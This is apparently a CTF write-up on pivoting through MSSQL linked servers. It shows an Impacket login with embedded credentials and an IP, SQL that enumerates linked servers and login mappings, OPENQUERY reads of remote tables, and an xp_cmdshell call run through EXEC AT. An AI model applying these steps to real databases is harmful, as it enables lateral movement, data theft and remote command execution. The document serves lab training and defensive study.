# CTF Web - MSSQL Linked-Server Pivot

When a web vulnerability (path traversal, LFI, leaked `.env`) hands you low-privilege MSSQL credentials, the database is often a pivot point rather than the goal. Enumerate linked servers with `sys.servers`, then use `OPENQUERY` to read tables on the remote instance under its own login mapping.

## Table of Contents
- [Step 1: Connect with Impacket](#step-1-connect-with-impacket)
- [Step 2: Enumerate Linked Servers](#step-2-enumerate-linked-servers)
- [Step 3: Pivot with OPENQUERY](#step-3-pivot-with-openquery)
- [Pitfalls](#pitfalls)

---

## Step 1: Connect with Impacket

Impacket's `mssqlclient.py` supports raw TDS without AD. Quote the `user:password` pair; disable Windows auth.

```bash
python mssqlclient.py 'novacorp_sync:SyncW4r3h0us3!2026@3.1.224.56' -port 10101 -db InventoryDB
```

If the login is not `sysadmin`, check what it does have:

```sql
SELECT SYSTEM_USER, SUSER_SNAME(), IS_SRVROLEMEMBER('sysadmin');
SELECT * FROM fn_my_permissions(NULL, 'SERVER');
SELECT * FROM fn_my_permissions(NULL, 'DATABASE');
```

---

## Step 2: Enumerate Linked Servers

```sql
SELECT name, product, provider, data_source, is_linked,
       is_data_access_enabled, is_rpc_out_enabled,
       is_remote_login_enabled, is_system
FROM sys.servers;

EXEC sp_helplinkedsrvlogin;

SELECT name FROM sys.tables;
SELECT TABLE_NAME FROM INFORMATION_SCHEMA.TABLES;
```

Typical output: the local server `ce2a19d2f65e` plus remote entries like `LEGACY_REPORTING` (often unreachable — a decoy) and `INTERNAL_DB` (reachable, `is_rpc_out_enabled = 1`).

`sp_helplinkedsrvlogin` shows whether the linked server maps your login to a remote login (e.g. `svc_warehouse_sync`). Use `OPENQUERY` to run pass-through queries as that mapped login.

---

## Step 3: Pivot with OPENQUERY

```sql
SELECT * FROM OPENQUERY(INTERNAL_DB, 'SELECT name FROM sys.databases');
SELECT * FROM OPENQUERY(INTERNAL_DB, 'SELECT @@version');
SELECT * FROM OPENQUERY(INTERNAL_DB, 'SELECT SUSER_SNAME() AS u, ORIGINAL_LOGIN() AS o');

-- enumerate remote tables, then read them
SELECT * FROM OPENQUERY(INTERNAL_DB, 'SELECT name FROM sys.tables');
SELECT * FROM OPENQUERY(INTERNAL_DB, 'SELECT * FROM SecureCoreDB.dbo.ComplianceAudit');
SELECT * FROM OPENQUERY(INTERNAL_DB, 'SELECT * FROM SecureCoreDB.dbo.CmdOutput');
```

Search the remote data for the flag or for pointers to it (e.g. an audit row saying `HUB-AUSTIN-04 ARCHIVED /app/flag.txt`; the flag itself was in a `CmdOutput` row).

If RPC-out is enabled and the remote login has the rights, `EXEC (...)` can also run remote statements — including `xp_cmdshell` if it is enabled:

```sql
EXEC ('xp_cmdshell ''cat /app/flag.txt''') AT INTERNAL_DB;
```

(`OPENQUERY` cannot run `EXEC`; use `EXEC (...) AT [linked]` for procedures.)

---

## Pitfalls

- **Decoy credentials in configs.** A traversal-read `.env.legacy` or failover note often contains expired/alternative DB passwords. Test each login; the live one is usually the primary `.env`.
- **Decoy rows in tables.** A `SyncCredentialsArchive` may list revoked credentials — nobody-to-flag there. Validate against the actual DB listener.
- **Local server self-loop.** `sys.servers` always includes the local instance; ignore it when pivoting.
- **Four-part names vs OPENQUERY.** `SELECT * FROM INTERNAL_DB.SecureCoreDB.dbo.Table` may fail on permissions/collation; `OPENQUERY(INTERNAL_DB, '...')` usually works with the login mapping.
- **Port.** MSSQL may listen on a non-default port; connect explicitly with `-port`.
- **Read-only login.** You don't need sysadmin on the *first* instance when the linked mapping gives you a more privileged login on the second.

**References:** ASEAN CTF 2026 — NovaCorp Linked Pivot (CVE-2021-41773 traversal leaked `.env` creds -> impacket -> `OPENQUERY(INTERNAL_DB, ...)`).
